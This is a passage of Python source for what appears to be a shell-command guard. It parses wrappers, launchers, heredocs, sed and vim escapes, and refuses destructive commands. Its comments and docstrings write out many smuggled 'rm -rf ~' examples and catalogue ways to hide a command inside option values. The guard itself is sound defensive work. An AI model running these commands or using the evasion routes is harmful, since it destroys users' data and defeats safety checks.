        spelled = _resolve_echo(sub) if "echo" in sub else sub
        sargv = argv if spelled == sub else _command_argv(_tokens(spelled))
        hit = (
            _match(sub, extra)
            or _match(" ".join(argv), extra)
            or _simple_check(sub)
            or _rm_check(argv, dirs, home)
            or _find_check(argv, dirs, home)
            or _git_push_check(argv)
            or _exec_option_check(words, argv)
            or _env_dump_check(sub)
            or _fetch_run_check(argv, parsed.sub_payloads[k])
            or _destroy_check(argv, sub, home, dirs)
            or _download_run_check(argv, fetched)
            or (sargv is not argv and (_rm_check(sargv, dirs, home) or _git_push_check(sargv)))
            or _run_scan(words, dirs, home, 0)
            or _raw_text_scan(sub, words, argv, dirs, home)
            or _heredoc_code_scan(parsed.heredocs[k], parsed.code_heredoc[k], extra, dirs)
            or (
                argv
                and not _raw_exempt(words, argv)
                and os.path.basename(argv[0]) not in _MESSAGE_PROGRAMS
                and _payload_line_check(argv[1:], extra, home)
            )
        )
        if hit:
            return hit
        fetched.update(_download_targets(argv, sub))
        dirs.follow(argv, sub)
    hit = _pipeline_check(parsed.pipelines) or _xargs_rm_check(parsed.pipelines, dirs, home)
    if hit:
        return hit
    for child, ks in zip(parsed.children, parsed.child_subs, strict=True):
        start = [where[k] for k in ks if k in where]
        if starts is not None:
            starts[id(child)] = dirs.spawn(start)  # a copy the check below does not move (see _check_nested_expanded)
        hit = _match(child.clean, extra) or _check_parsed(child, extra, dirs.spawn(start), starts)
        if hit:
            return hit
    return None


#: Programs that only read their arguments as text (a message, a pattern, a name to look up): the run scan below
#: skips their command lines, so ``echo rm -rf ~`` or ``rg 'rm -rf ~' docs`` is not a delete.
_TEXT_PROGRAMS = frozenset(
    {"echo", "printf", "grep", "egrep", "fgrep", "rg", "ag", "man", "help", "type", "which", "apropos", "whatis"}
)
_TEXT_GIT_SUBS = frozenset({"commit", "tag", "log", "notes"})
#: Options whose value is a message or a pattern: a run is not read from that value (``hg commit -m 'rm -rf ~'``).
_TEXT_VALUE_OPTS = frozenset({"-m", "--message", "-e", "--regexp", "-F", "--file", "-p", "--pattern"})
#: Programs whose ``-m``/``--message`` value is a message even though the program is not a text program.
_MESSAGE_PROGRAMS = frozenset({"hg"})
_MESSAGE_OPTS = frozenset({"-m", "--message"})
#: Words that end a run: shell operators inside a quoted payload and tmux's ``\;`` command separator.
_RUN_ENDS = frozenset({";", "\\;", "&&", "||", "|", "&", "|&"})
#: How deep the run scan reads quoted multi-word arguments (``a 'b "rm -rf ~"'`` is two levels).
_RUN_SCAN_DEPTH = 3


def _text_only(argv: list[str]) -> bool:
    if not argv:
        return False
    name = os.path.basename(argv[0])
    if name == "sg":
        return _ast_grep(argv)
    if _text_exec_values(argv):
        return False  # rg --pre, man -P: a program runs (see _TEXT_EXEC_OPTS)
    return name in _TEXT_PROGRAMS or (name == "git" and _git_sub(argv)[0] in _TEXT_GIT_SUBS)


def _text_value_opts(argv: list[str]) -> frozenset[str]:
    """The options whose value the program of ``argv`` reads as text: _TEXT_VALUE_OPTS for a text program
    (_text_only), ``-m``/``--message`` for a message program (``hg commit -m``), none for any other program, which may
    run the value (``watch -p CMD``, ``tar -F CMD``, ``hg -e CMD``)."""
    if _text_only(argv):
        return _TEXT_VALUE_OPTS
    return _MESSAGE_OPTS if argv and os.path.basename(argv[0]) in _MESSAGE_PROGRAMS else frozenset()


def _run_scan(words: list[str], dirs: _Dirs, home: str, depth: int) -> str | None:
    """The backstop behind the launcher readings (_command_argv): every run of words in the command line, from any word
    to the next separator, is checked as if it were the command, so ``anylauncher --opt v rm -rf ~`` is refused
    whatever the launcher. Quoted multi-word arguments are split as shell code and scanned the same way, to
    _RUN_SCAN_DEPTH levels (``script --comm 'rm -rf ~'``, ``tmux split 'rm -rf ~'``). Text programs (_text_only) and
    the values of their message/pattern options (_text_value_opts) are not read; their env assignments and git's own
    options are (_text_args_start). Each word is read as the commands derived from it too (_run_heads)."""
    if _text_only(_command_argv(words)):
        return _segment_scan(words, dirs, home, depth)
    start = 0
    for i, w in enumerate(words + [";"]):
        if w not in _RUN_ENDS:
            continue
        hit = _segment_scan(words[start:i], dirs, home, depth)
        if hit:
            return hit
        start = i + 1
    return None


def _text_args_start(seg: list[str]) -> int:
    """Where the text arguments of a text program (_text_only) start in ``seg``: its env assignments and, for git, its
    own options before the subcommand stay read (``GIT_PAGER='rm -rf ~' git log``, ``git -ccore.pager=... log``)."""
    argv = _command_argv(seg)
    if not _text_only(argv):
        return len(seg)
    tail = _git_sub(argv)[1] if os.path.basename(argv[0]) == "git" else argv[1:]
    return max(0, len(seg) - len(tail))


#: Prefixes that make the rest of a word a command line: vim/less ``!CMD``, ``:!CMD``, ``+!CMD``, ``+:!CMD``, an
#: input filter ``|CMD`` (``LESSOPEN``), a git alias ``!CMD``.
_RUN_PREFIXES = ("+:!", "+!", ":!", "!", "|")
#: How many ``=``/``:`` of one word start a value read as a command (``--checkpoint-action=exec=CMD`` is two).
_RUN_VALUE_SPLITS = 4
#: One Ex address: ``.``, ``$``, ``%``, a line number, a mark, a search, each with optional ``+N``/``-N`` offsets.
_EX_ADDR = r"(?:[.$%]|\d+|'[a-zA-Z<>]|/[^/]*/|\?[^?]*\?)(?:\s*[+-]\d*)*"
#: A vim filter through a command over an Ex range (``%!CMD``, ``1,$!CMD``, ``+'silent .!CMD'``).
_EX_RANGE_FILTER = re.compile(rf"\+?:?\s*(?:silent!?\s+)?:?\s*{_EX_ADDR}(?:\s*[,;]\s*{_EX_ADDR})*\s*!")
_SHELLS = frozenset({"sh", "bash", "zsh", "dash", "ksh"})


def _run_heads(w: str) -> list[tuple[str, bool]]:
    """The texts a program may run from word ``w``, each with whether a run prefix (_RUN_PREFIXES) led to it: the
    word, the value after each of its first _RUN_VALUE_SPLITS ``=``/``:`` (``--to-command=CMD``, ``-cKEY=CMD``,
    ``NAME=CMD``), the tail of a glued short option (``-cCMD``), each with a run prefix stripped, and a git
    ``ext::CMD`` URL with ``%`` read as a space. Bounded: a few slices of ``w`` each."""
    tails = [w]
    if len(w) > 2 and w[0] == "-" and w[1] != "-":
        tails.append(w[2:])
    at = -1
    for _ in range(_RUN_VALUE_SPLITS):
        eq, colon = w.find("=", at + 1), w.find(":", at + 1)
        at = min((p for p in (eq, colon) if p >= 0), default=-1)
        if at < 0:
            break
        tails.append(w[at + 1 :])
    heads = [(t, False) for t in tails]
    for t in tails:
        p = t[7:] if t.startswith("silent !") else next((t[len(x) :] for x in _RUN_PREFIXES if t.startswith(x)), None)
        m = None if p else _EX_RANGE_FILTER.match(t)
        p = t[m.end() :] if m else p
        if p:
            heads.append((p.lstrip(), True))
    if w.startswith("ext::"):
        heads.append((w[5:].replace("%", " "), False))
    return heads


def _quoted_scan(text: str, dirs: _Dirs, home: str, depth: int) -> str | None:
    """A quoted multi-word argument split as shell code and scanned like a command line (see _run_scan)."""
    for sub in split_commands(text):
        hit = (
            _simple_check(sub)
            or _destroy_check(_command_argv(_tokens(sub)), sub, home, dirs)
            or _run_scan(_tokens(sub), dirs, home, depth + 1)
        )
        if hit:
            return hit
    return None


#: A sed ``s`` command and its flags: ``s/RE/REPL/FLAGS`` with any delimiter, at the start of a word or after a
#: separator or an address; the ``e`` flag runs the replaced pattern space, so REPL is a command line.
_SED_PART = r"(?:\\.|(?!\1)[^\\])*"
_SED_SUBST = re.compile(rf"(?:^|(?<=[\s;{{}}0-9$/!,=]))s([^\\\n]){_SED_PART}\1({_SED_PART})\1([a-zA-Z0-9]*)")
_SEDS = frozenset({"sed", "gsed"})
#: A sed ``e`` command glued to its command (``1erm -rf ~``, ``$erm``, ``/x/erm``, ``1!erm``): an ``e`` at the start
#: of a word or after a separator, an address or a ``!``, and the rest of its line, which sed runs as a command.
_SED_EXEC_CMD = re.compile(r"(?:^|(?<=[\s;{}0-9$/!,IM~+]))e(?=[^\s;}])([^\n]*)")


def _sed_exec_scan(seg: list[str], dirs: _Dirs, home: str, depth: int) -> str | None:
    """``sed 's/.*/rm -rf ~/e'``: the replacement of an ``s`` command with the ``e`` flag is scanned as a command."""
    argv = _command_argv(seg)
    if argv and os.path.basename(argv[0]) in _ANY_ARG_LAUNCHERS:  # ``find . -exec sed '1erm -rf ~' {} +``
        argv = argv[next((i for i, w in enumerate(argv) if os.path.basename(w) in _SEDS), len(argv)) :]
    if not argv or os.path.basename(argv[0]) not in _SEDS or depth >= _RUN_SCAN_DEPTH:
        return None
    repls = dict.fromkeys(m.group(2) for w in argv[1:] for m in _SED_SUBST.finditer(w) if "e" in m.group(3))
    # the spaced ``1e rm -rf ~`` is read by the raw-text scan; the glued one is not (``erm`` is no run start)
    budget = _RUN_SCAN_BUDGET
    for w in argv[1:]:
        for m in _SED_EXEC_CMD.finditer(w):
            budget -= len(m.group(1))  # ``1e1e1e...`` reads each rest of the line: n^2 characters
            if budget < 0:
                return "scan-budget"
            repls.setdefault(m.group(1))
    return next((hit for r in repls if (hit := _quoted_scan(r, dirs, home, depth))), None)


#: How many words the runs of one segment may read in all: each run reads to the end of the segment, so a segment of
#: n run starts (``x rm rm rm ...``, ``x -ca=rm -ca=rm ...``) read n^2 words. Past this it is refused (``scan-budget``).
_RUN_SCAN_BUDGET = 100_000


def _segment_scan(seg: list[str], dirs: _Dirs, home: str, depth: int) -> str | None:
    budget = _RUN_SCAN_BUDGET
    text_opts = _text_value_opts(_command_argv(seg))
    sed_hit = _sed_exec_scan(seg, dirs, home, depth)
    if sed_hit:
        return sed_hit
    for i in range(_text_args_start(seg)):
        if i and seg[i - 1] in text_opts:
            continue
        w = seg[i]
        if any(c.isspace() for c in w):
            hit = _quoted_scan(w, dirs, home, depth) if depth < _RUN_SCAN_DEPTH else None
            if hit:
                return hit
        for k, (head, prefixed) in enumerate(_run_heads(w)):
            if any(c.isspace() for c in head):
                # a quoted word is split above; a derived one only when its splitting differs (ext:: with %)
                hit = _quoted_scan(head, dirs, home, depth) if k and depth < _RUN_SCAN_DEPTH and "%" in w else None
                if hit:
                    return hit
                continue
            name = os.path.basename(head)
            if prefixed and name in _SHELLS and seg[i + 1 : i + 2] != ["-c"]:
                return "shell-escape-command"  # vim/less ``!sh``, ``+!bash``: an interactive shell from a command line
            if name not in _RUN_PROGRAMS and not name.startswith("mkfs"):
                continue  # only a program the checks below refuse starts a run
            budget -= len(seg) - i
            if budget < 0:
                return "scan-budget"
            argv = _command_argv([head, *seg[i + 1 :]])
            hit = (
                _rm_check(argv, dirs, home)
                or _find_check(argv, dirs, home)
                or _git_push_check(argv)
                or _destroy_check(argv, shlex.join([head, *seg[i + 1 :]]), home, dirs)
            )
            if hit:
                return hit
    return None


#: A pending heredoc: (delimiter, ``<<-`` strips leading tabs, quoted).
HeredocWord = tuple[str, bool, bool]


def _heredoc_word(text: str, i: int) -> tuple[int, HeredocWord | None]:
    """The ``<<``/``<<-`` at ``i`` and its delimiter word, read the way bash reads it: the whole word up to a blank or
    an operator, quotes removed; a quote or a backslash anywhere in it makes the body data (``E'OF'`` is ``EOF``,
    quoted). Returns the index after the word, and None when the word is missing or bash versions read it differently
    (``$'EOF'``, ``\\<newline>``, an open quote, ``$(``): the caller then cannot tell where the body ends."""
    tabs = text.startswith("<<-", i)
    i += 3 if tabs else 2
    n = len(text)
    while i < n and text[i] in " \t":
        i += 1
    start, word, quoted = i, [], False
    while i < n and text[i] not in " \t\n;&|()<>":
        c = text[i]
        if c == "\\" and i + 1 < n and text[i + 1] != "\n":
            word.append(text[i + 1])
            quoted, i = True, i + 2
        elif c in "'\"" and (j := text.find(c, i + 1)) > 0 and not (c == '"' and re.search(r"[\\$`]", text[i:j])):
            word.append(text[i + 1 : j])
            quoted, i = True, j + 1
        elif c in "\\'\"`" or text.startswith(("$'", '$"', "$(", "${", "$["), i) or (c == "#" and i == start):
            return i, None
        else:
            word.append(c)
            i += 1
    return i, (("".join(word), tabs, quoted) if i > start else None)


def _skip_heredoc_bodies(text: str, i: int, delims: list[HeredocWord], bodies: list[str] | None = None) -> int:
    """From the start of a line at ``i``, skip the bodies of the pending heredocs ``delims`` (consumed). A body ends at
    the first line that is exactly its delimiter (``<<-`` strips leading tabs only); in an unquoted body a line that
    ends in an odd number of backslashes runs on into the next before that comparison, as in bash. ``bodies``
    collects the text of each body, without its delimiter line."""
    n = len(text)
    while delims:
        delim, tabs, quoted = delims.pop(0)
        start = end = i
        while i < n:
            end, line = i, ""
            while True:
                eol = text.find("\n", i)
                eol = n if eol < 0 else eol
                part, i = text[i:eol], eol + 1
                if quoted or (len(part) - len(part.rstrip("\\"))) % 2 == 0 or i >= n:
                    line += part
                    break
                line += part[:-1]
            if (line.lstrip("\t") if tabs else line) == delim:
                break
        else:
            end = n  # no delimiter line: the body runs to the end of the text
        if bodies is not None:
            bodies.append(text[start:end])
    return i


def _subst_payload(text: str, at: int, end: int) -> str:
    """The payload of the ``$(``/``<(``/``>(`` at ``at`` that closes at ``end``. ``$((...))`` is arithmetic: its payload
    is the ``((...))`` command it equals, where a ``<<`` is a shift."""
    return text[at + 1 : end + 1] if text.startswith("$((", at) else text[at + 2 : end]


def _backtick_end(text: str, at: int) -> int:
    """Index of the backtick that closes the one at ``at``: the first one no backslash escapes; -1 when none does."""
    j, n = at + 1, len(text)
    while j < n and text[j] != "`":
        j += 2 if text[j] == "\\" else 1
    return j if j < n else -1


def _unescape_backticks(payload: str, dquoted: bool = False) -> str:
    """The command bash runs for a backtick ``payload``: a backslash before `` ` ``, ``\\`` or ``$`` (in double quotes
    also before ``"``) is dropped, any other stays (``\\x`` is ``\\x``)."""
    escaped = '\\`$"' if dquoted else "\\`$"
    return re.sub(r"\\([\s\S])", lambda m: m.group(1) if m.group(1) in escaped else m.group(0), payload)


def _body_payloads(body: str, budget: list[int] | None = None) -> tuple[list[str], bool]:
    """The ``$(...)`` and backtick payloads of an unquoted heredoc body (the shell runs them), and whether one is
    unterminated or read differently by bash and dash. Quotes mean nothing in a body, a backslash escapes the next
    character (``\\$(x)`` is text) and ``\\<newline>`` is removed, as on the command line (``$\\<newline>(x)``
    runs)."""
    body = re.sub(r"\\([\s\S])", lambda m: "" if m.group(1) == "\n" else m.group(0), body)
    out: list[str] = []
    unsure = False
    i, n = 0, len(body)
    while i < n:
        c = body[i]
        if c == "\\":
            i += 2
        elif body.startswith("$(", i):
            end = _match_paren(body, i + 1, budget=budget)
            if end < 0:  # unbalanced, or past the scan budget
                return [*out, body[i + 2 :]], True
            out.append(_subst_payload(body, i, end))
            i = end + 1
        elif c == "`":
            j = _backtick_end(body, i)
            # bash keeps the backslash of `\"` in the backticks of a body, dash drops it: both readings are checked,
            # and a payload the two read differently is unsure
            raw = body[i + 1 :] if j < 0 else body[i + 1 : j]
            readings = list(dict.fromkeys([_unescape_backticks(raw), _unescape_backticks(raw, dquoted=True)]))
            out += dict.fromkeys([raw, *readings])  # the raw text too, as before the unescaping
            if j < 0:
                return out, True
            unsure = unsure or len(readings) > 1
            i = j + 1
        else:
            i += 1
    return out, unsure


@lru_cache(maxsize=64)
def _compiled_extra(patterns: tuple[str, ...]) -> tuple:
    """User config hardline regexes compiled once: _match runs on every bash call (_hardline validated them)."""
    out = []
    for rx in patterns:
        if not rx.strip():
            continue  # a blank pattern would match every command (config load and doctor name it)
        try:
            out.append(re.compile(rx))
        except (re.error, OverflowError, RecursionError):
            continue  # _hardline reports the bad entry and substitutes UNREADABLE_HARDLINE
    return tuple(out)


def _match(text: str, extra_patterns: list[str] | None) -> str | None:
    for name, rx in _COMPILED:
        if rx.search(text):
            return name
    if extra_patterns:
        for i, rx in enumerate(_compiled_extra(tuple(extra_patterns))):
            if rx.search(text):
                return f"config-hardline-{i}"
    return None


def _simple_check(sub: str) -> str | None:
    for name, rx in _COMPILED_SIMPLE:
        if rx.search(sub):
            return name
    return None


@lru_cache(maxsize=64)
def _split_words(sub: str) -> tuple[str, ...]:
    try:
        return tuple(shlex.split(sub, posix=True))
    except ValueError:
        return tuple(sub.split())


def _tokens(sub: str) -> list[str]:
    """shlex words of ``sub``. shlex is slow and the same text is split again for each reading of a nested command, so
    the result is cached (a copy is returned: callers edit it)."""
    return list(_split_words(sub))


def _unit_end(text: str, i: int) -> int:
    """Index of the last character of the ``$(...)``, backtick or ``${...}`` at ``i``, read as one unit as the shell
    reads it (the quotes in it are its own); -1 when none starts there, -2 when it does not close. Nested ``${`` are
    counted, not recursed into, so no depth of them is left unread."""
    if text.startswith("$(", i):
        end = _match_paren(text, i + 1)
        return end if end >= 0 else -2
    if text.startswith("`", i):
        end = _backtick_end(text, i)
        return end if end >= 0 else -2
    if not text.startswith("${", i):
        return -1
    depth, j, n = 1, i + 2, len(text)
    while j < n:
        c = text[j]
        if c == "\\":
            j += 2
        elif c in "'\"":
            k = text.find(c, j + 1)
            if k < 0:
                return -2
            j = k + 1
        elif text.startswith("${", j):
            depth += 1
            j += 2
        elif c == "}":
            depth -= 1
            if depth == 0:
                return j
            j += 1
        elif text.startswith("$(", j) or c == "`":
            end = _unit_end(text, j)  # _match_paren or _backtick_end: no recursion
            if end < 0:
                return -2
            j = end + 1
        else:
            j += 1
    return -2


def _unquoted_brace(unit: str) -> str:
    """The text an unquoted ``${...}`` gives the command it is an argument of when its word is used: the shell removes
    the quotes and backslashes of the word (``${x:+'`a`'}`` hands on `` `a` ``); ``$(...)`` and backticks stay as
    written, and ``"..."`` drops only the backslashes it drops on the command line."""
    out: list[str] = []
    i, n = 0, len(unit)
    while i < n:
        c = unit[i]
        if c == "\\":
            out.append(unit[i + 1 : i + 2])
            i += 2
        elif c == "'":
            j = unit.find("'", i + 1)
            j = n if j < 0 else j
            out.append(unit[i + 1 : j])
            i = j + 1
        elif c == '"':
            j = i + 1
            while j < n and unit[j] != '"':
                if unit[j] == "\\" and j + 1 < n:
                    nxt = unit[j + 1]
                    out.append(nxt if nxt in '$`"\\' else unit[j : j + 2])
                    j += 2
                elif not unit.startswith("${", j) and (end := _unit_end(unit, j)) >= 0:
                    out.append(unit[j : end + 1])
                    j = end + 1
                else:
                    out.append(unit[j])
                    j += 1
            i = j + 1
        elif not unit.startswith("${", i) and (end := _unit_end(unit, i)) >= 0:
            out.append(unit[i : end + 1])
            i = end + 1
        else:
            out.append(c)
            i += 1
    return "".join(out)


def _dquoted_brace(unit: str) -> str:
    """The ``${...}`` ``unit`` of a double-quoted word as the shell passes it on: bash and dash drop the backslash of
    `` \\` ``, ``\\$``, ``\\"``, ``\\\\`` and ``\\}`` in it and remove ``\\<newline>`` (any other ``\\x`` stays), so the
    inner shell of ``bash -c "${x:+\\`y\\`}"`` runs ``y``. The ``$(...)`` and backtick units in it are kept as written:
    the outer shell runs them and parse reads them."""
    out: list[str] = []
    i, n = 0, len(unit)
    while i < n:
        c = unit[i]
        if c == "\\" and i + 1 < n:
            nxt = unit[i + 1]
            out.append(nxt if nxt in '$`"\\}' else "" if nxt == "\n" else unit[i : i + 2])
            i += 2
        elif (c == "`" or unit.startswith("$(", i)) and (end := _unit_end(unit, i)) >= 0:
            out.append(unit[i : end + 1])
            i = end + 1
        else:
            out.append(c)
            i += 1
    return "".join(out)


def _shell_words(sub: str, unquote_braces: bool = False, dquoted_braces: bool = True) -> list[str]:
    """``sub`` split into words with quotes removed as the shell removes them: like :func:`_tokens`, except that in
    double quotes a backslash before `` ` ``, ``$`` or a newline goes too (shlex keeps it), so the argument of
    ``bash -c "echo \\`x\\`"`` is the line the inner shell runs, and a ``$(...)``, backtick or ``${...}`` is one unit
    whose quotes are its own (see _unit_end). With ``unquote_braces`` an unquoted ``${...}`` is read as the text its
    word gives instead (see _unquoted_brace); with ``dquoted_braces`` a ``${...}`` in double quotes loses the
    backslashes the shell drops there (see _dquoted_brace), without it it is kept as written. An open quote or unit
    falls back to :func:`_tokens`."""
    words: list[str] = []
    word: list[str] | None = None
    i, n = 0, len(sub)
    while i < n:
        c = sub[i]
        if c in " \t\n":
            if word is not None:
                words.append("".join(word))
                word = None
            i += 1
            continue
        word = [] if word is None else word
        if c == "\\":
            word.append(sub[i + 1 : i + 2].replace("\n", ""))  # \<newline> joins lines
            i += 2
        elif (end := _unit_end(sub, i)) != -1:
            if end < 0:
                return _tokens(sub)
            unit = sub[i : end + 1]
            word.append(_unquoted_brace(unit) if unquote_braces and unit.startswith("${") else unit)
            i = end + 1
        elif c == "'":
            j = sub.find("'", i + 1)
            if j < 0:
                return _tokens(sub)
            word.append(sub[i + 1 : j])
            i = j + 1
        elif c == '"':
            j = i + 1
            while j < n and sub[j] != '"':
                if sub[j] == "\\" and j + 1 < n:
                    nxt = sub[j + 1]
                    word.append(nxt if nxt in '$`"\\' else "" if nxt == "\n" else sub[j : j + 2])
                    j += 2
                elif (end := _unit_end(sub, j)) != -1:
                    if end < 0:
                        return _tokens(sub)
                    unit = sub[j : end + 1]
                    word.append(_dquoted_brace(unit) if dquoted_braces and unit.startswith("${") else unit)
                    j = end + 1
                else:
                    word.append(sub[j])
                    j += 1
            if j >= n:
                return _tokens(sub)
            i = j + 1
        else:
            word.append(c)
            i += 1
    if word is not None:
        words.append("".join(word))
    return words


def _strip_wrappers(tokens: list[str]) -> list[str]:
    """Drop leading sudo/env/nohup/... (with their VAR=x, -flag and numeric arguments) to reach the real command."""
    i = 0
    while i < len(tokens):
        t = tokens[i]
        assignment = "=" in t and not t.startswith("=") and t.split("=", 1)[0].isidentifier()
        numeric = i > 0 and tokens[i - 1] in ("timeout", "nice", "ionice") and t[:1].isdigit()
        if t in _WRAPPERS or t.startswith("-") or assignment or numeric:
            i += 1
            continue
        break
    return tokens[i:]


def _is_assignment(t: str) -> bool:
    return "=" in t and not t.startswith("=") and t.split("=", 1)[0].isidentifier()


#: Reserved words, braces and ``!`` that open or close a compound command in front of the command it runs (``if rm
#: ...``, ``then rm ...``, ``do rm ...``, ``{ rm ...``, ``! rm ...``, ``f() { rm ...``): the shell runs the command
#: after them, so the checks look past them (see _command_argv). ``(`` and ``)`` already split commands (see _scan) and
#: ``time`` is a wrapper.
_RESERVED_LEADERS = frozenset(
    {"{", "}", "!", "if", "then", "elif", "else", "fi", "while", "until", "do", "done", "esac"}
)
#: Compound-command headers that run nothing themselves: ``for NAME in WORDS``, ``select NAME in WORDS``, ``case WORD
#: in``. A ``$(...)`` in them is a payload, checked on its own.
_RESERVED_HEADERS = frozenset({"for", "select", "case"})
_RESERVED_WORDS = _RESERVED_LEADERS | _RESERVED_HEADERS | {"function", "coproc"}


def _past_reserved(tokens: list[str]) -> list[str]:
    """``tokens`` from the command the shell runs: past the leading reserved words, braces and ``!`` (nested ones
    too: ``{ { if ! rm``), ``function NAME`` and ``coproc [NAME]``; empty for a for/select/case header."""
    i, n = 0, len(tokens)
    while i < n:
        t = tokens[i]
        if t in _RESERVED_LEADERS:
            i += 1
        elif t in _RESERVED_HEADERS:
            return []
        elif t == "function":
            i += 2  # ``function NAME { ...``; ``function f()`` is split at the ``(``
        elif t == "coproc":
            i += 1
            if i + 1 < n and tokens[i + 1] == "{" and tokens[i].isidentifier():
                i += 1  # ``coproc NAME { ...; }``: a name only comes before a compound command
        else:
            break
    return tokens[i:]


#: How many times :func:`_command_argv` may switch between wrappers and reserved words or busybox in one simple command
#: (``time { sudo busybox env`` is three). Every switch copies the rest of the words, so an endless alternation
#: (``time { time { ...``) would cost the square of its length; past the cap the command is denied (``scan-depth``).
_ARGV_MAX_ROUNDS = 32


class _TooDeep(Exception):
    """A simple command alternates wrappers and reserved words more often than _ARGV_MAX_ROUNDS: what it runs was not
    read, so check() denies it (``scan-depth``) and parse() marks it too deep."""


def _command_argv(tokens: list[str]) -> list[str]:
    """:func:`normalize_argv` of the command that runs past the reserved words in front of it (see _past_reserved)
    and through ``busybox APPLET`` (``busybox rm``, ``busybox env``, ``busybox sh -c``), in any order and nesting
    (``time { busybox rm``, ``sudo busybox env``). The hardline checks read this; the engine keeps its own reading.
    Raises _TooDeep past _ARGV_MAX_ROUNDS switches."""
    argv = tokens
    # a round drops the reserved words in front, then the wrappers/eval (normalize_argv), then one busybox
    for _ in range(_ARGV_MAX_ROUNDS):
        argv = normalize_argv(_past_reserved(argv))
        if argv[:1] == ["busybox"] and len(argv) > 1 and not argv[1].startswith("-"):
            argv = argv[1:]
        elif argv and (inner := _launched_argv(argv)):  # flock, screen, setpriv, ... (see _LAUNCH_SPECS)
            argv = inner
        elif not argv or argv[0] not in _RESERVED_WORDS:
            return argv
    raise _TooDeep


#: Wrapper option arity for :func:`normalize_argv`: (short options taking a value, long options taking a value,
#: positional arguments before the wrapped command).
_WRAPPER_SPECS: dict[str, tuple[str, frozenset[str], int]] = {
    "timeout": ("sk", frozenset({"--signal", "--kill-after"}), 1),
    "nice": ("n", frozenset({"--adjustment"}), 0),
    "sudo": (
        "ugpCDrtUT",
        frozenset({"--user", "--group", "--prompt", "--chdir", "--close-from", "--role", "--type", "--other-user"}),
        0,
    ),
    "doas": ("uC", frozenset(), 0),
    "env": ("uSCa", frozenset({"--unset", "--split-string", "--chdir", "--argv0", "--env0-from"}), 0),
    "xargs": (
        "nIPdLaEs",
        frozenset({"--max-args", "--max-procs", "--delimiter", "--max-lines", "--arg-file", "--eof", "--max-chars"}),
        0,
    ),
    "parallel": (
        "aCdEIjLlNnS",
        frozenset(
            {"--arg-file", "--colsep", "--delimiter", "--eof", "--replace", "--jobs", "--max-lines", "--max-args"}
            | {"--max-replace-args", "--sshlogin", "--results", "--joblog", "--workdir", "--timeout", "--retries"}
        ),
        0,
    ),
    "stdbuf": ("ioe", frozenset({"--input", "--output", "--error"}), 0),
    "ionice": ("cnpPu", frozenset({"--class", "--classdata", "--pid", "--pgid", "--uid"}), 0),
    "nohup": ("", frozenset(), 0),
    "exec": ("a", frozenset(), 0),
    "command": ("", frozenset(), 0),
    "builtin": ("", frozenset(), 0),
    "time": ("fo", frozenset({"--format", "--output"}), 0),
    "chrt": ("TPD", frozenset({"--sched-runtime", "--sched-period", "--sched-deadline"}), 1),
    "taskset": ("", frozenset(), 1),
    "setsid": ("", frozenset(), 0),
}
#: Every long option of GNU env (``--argv0``/``-a`` and ``--env0-from`` are newer than coreutils 9.4). getopt_long
#: takes any unambiguous prefix of one (``env --u PATH`` is ``env --unset PATH``), so :func:`_env_long_option`
#: resolves a prefix against the whole list, not only the ones taking a value.
_ENV_LONG_OPTS = (
    "--ignore-environment",
    "--null",
    "--unset",
    "--chdir",
    "--split-string",
    "--argv0",
    "--env0-from",
    "--block-signal",
    "--default-signal",
    "--ignore-signal",
    "--list-signal-handling",
    "--debug",
    "--help",
    "--version",
)
#: Wrapper options whose value names a file the wrapper reads and hands on as text: ``xargs -a FILE echo`` prints FILE.
_WRAPPER_READ_OPTS: dict[str, tuple[str, frozenset[str]]] = {"xargs": ("a", frozenset({"--arg-file"}))}
#: Wrapper options whose value is the directory the wrapped command runs in: ``env -C DIR`` / ``--chdir``,
#: ``sudo -D DIR`` / ``--chdir`` (git's ``-C DIR`` is handled in :func:`normalize_argv`).
_WRAPPER_CHDIR_OPTS: dict[str, tuple[str, frozenset[str]]] = {
    "env": ("C", frozenset({"--chdir"})),
    "sudo": ("D", frozenset({"--chdir"})),
}
#: What ``xargs -i`` and ``--replace`` swap for each input item when they are given no string.
_XARGS_REPLACE = "{}"
#: git options before the subcommand that take a value (``git -C dir push`` is ``git push``).
_GIT_VALUE_OPTS = frozenset({"-C", "-c", "--git-dir", "--work-tree", "--namespace", "--super-prefix", "--config-env"})
#: ssh client short options taking a value.
SSH_VALUE_OPTS = {"ssh": "BbcDEeFIiJLlmOoPpQRSWw", "scp": "cDFiJloPSX", "sftp": "BbcDFiJloPRSsX"}
#: ``-o Keyword=value`` / ``-o 'Keyword value'`` whose value is a command line (ProxyCommand, LocalCommand,
#: RemoteCommand, KnownHostsCommand).
_SSH_COMMAND_OPTION = re.compile(r"\s*[A-Za-z]*command(?:\s*=|\s)\s*(.*)", re.IGNORECASE | re.DOTALL)

#: Programs that run the command in their arguments but are no _WRAPPER_SPECS wrapper, so the engine keeps them as the
#: command (a rule decides ``flock /tmp/l make`` and ``screen -dm make`` as written): the hardline checks look at what
#: they run (see :func:`_launched_argv`), so ``flock /tmp/l rm -rf ~`` is refused like ``nohup rm -rf ~``. Option
#: arity as in _WRAPPER_SPECS: (short options taking a value, long options taking a value, positionals before the
#: command).
_LAUNCH_SPECS: dict[str, tuple[str, frozenset[str], int]] = {
    "flock": ("wEc", frozenset({"--wait", "--timeout", "--conflict-exit-code", "--command"}), 1),  # past the lock file
    "setpriv": (
        "",
        frozenset(
            {"--reuid", "--regid", "--groups", "--inh-caps", "--ambient-caps", "--bounding-set", "--securebits"}
            | {"--pdeathsig", "--selinux-label", "--apparmor-profile", "--landlock-access", "--landlock-rule"}
            | {"--seccomp-filter", "--ruid", "--euid", "--rgid", "--egid"}
        ),
        0,
    ),
    "runuser": ("ugGcsw", frozenset({"--user", "--group", "--supp-group", "--command", "--shell"}), 0),
    "systemd-run": (
        "upEHMC",
        frozenset(
            {"--unit", "--property", "--setenv", "--host", "--machine", "--description", "--slice", "--uid", "--gid"}
            | {"--nice", "--working-directory", "--service-type", "--on-active", "--on-boot", "--on-startup"}
            | {"--on-unit-active", "--on-unit-inactive", "--on-calendar", "--timer-property", "--path-property"}
            | {"--socket-property", "--capsule", "--background", "--json"}
        ),
        0,
    ),
    "unshare": (
        "SGRw",
        frozenset({"--setuid", "--setgroups", "--root", "--wd", "--propagation", "--map-user", "--map-group"})
        | frozenset({"--map-users", "--map-groups", "--monotonic", "--boottime"}),
        0,
    ),
    "nsenter": ("tSG", frozenset({"--target", "--setuid", "--setgroups"}), 0),
    "chroot": ("", frozenset({"--userspec", "--groups"}), 1),  # past the new root
    "firejail": ("", frozenset(), 0),  # its options are --name=value
    "torsocks": ("upaP", frozenset({"--user", "--pass", "--address", "--port"}), 0),
